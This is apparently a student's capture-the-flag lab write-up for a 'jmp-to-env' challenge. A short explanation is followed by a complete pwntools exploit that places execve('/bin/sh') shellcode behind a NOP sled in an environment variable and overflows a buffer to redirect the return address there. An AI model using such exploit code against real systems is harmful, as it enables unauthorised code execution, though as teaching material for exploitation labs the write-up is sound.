## Description
So in this case, we can see that the buffer itself is quite small, and doesn't have enough space for our shellcode. Moreover, there is no functions within the binary we can jmp to that will print the flag. The title `jmp-to-env` suggests we need to redirect code execution into an environment variable, and as we learned in the last lab `env`, there is a variable called "environ" which stores the environment values. So I passed some execve /bin/sh shellcode into an environment variable with a big nopsled prepended to provide some flexibility, and used `telescope environ` to find a pointer to somewhere in the middle of the nopsled. I passed a payload which overflows the buffer and replaces the return pointer with this pointer. Useful reference was part of the phrack "smashing the stack for fun and profit" which describes this exact scenario. 
   
## Exploit
```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''

payload  = cyclic(cyclic_find(0x61656161))
payload += p32(0xdeadbeef)
payload += p32(0xffffdee9) #0xffffd3e5
exploit = b'\x90'*0x100 
exploit += asm(shellcode)
#payload += asm(shellcode)

print(payload)
print()
import os 
env = dict(os.environ)
env = {}
env['EXPL'] = exploit
p = process(['/home/lab03/jmp-to-env/target', payload], env=env)

# gdb.debug(['/home/lab03/jmp-to-env/target', payload], gdbscript='init-pwndbg', env=env)
p.interactive()
```
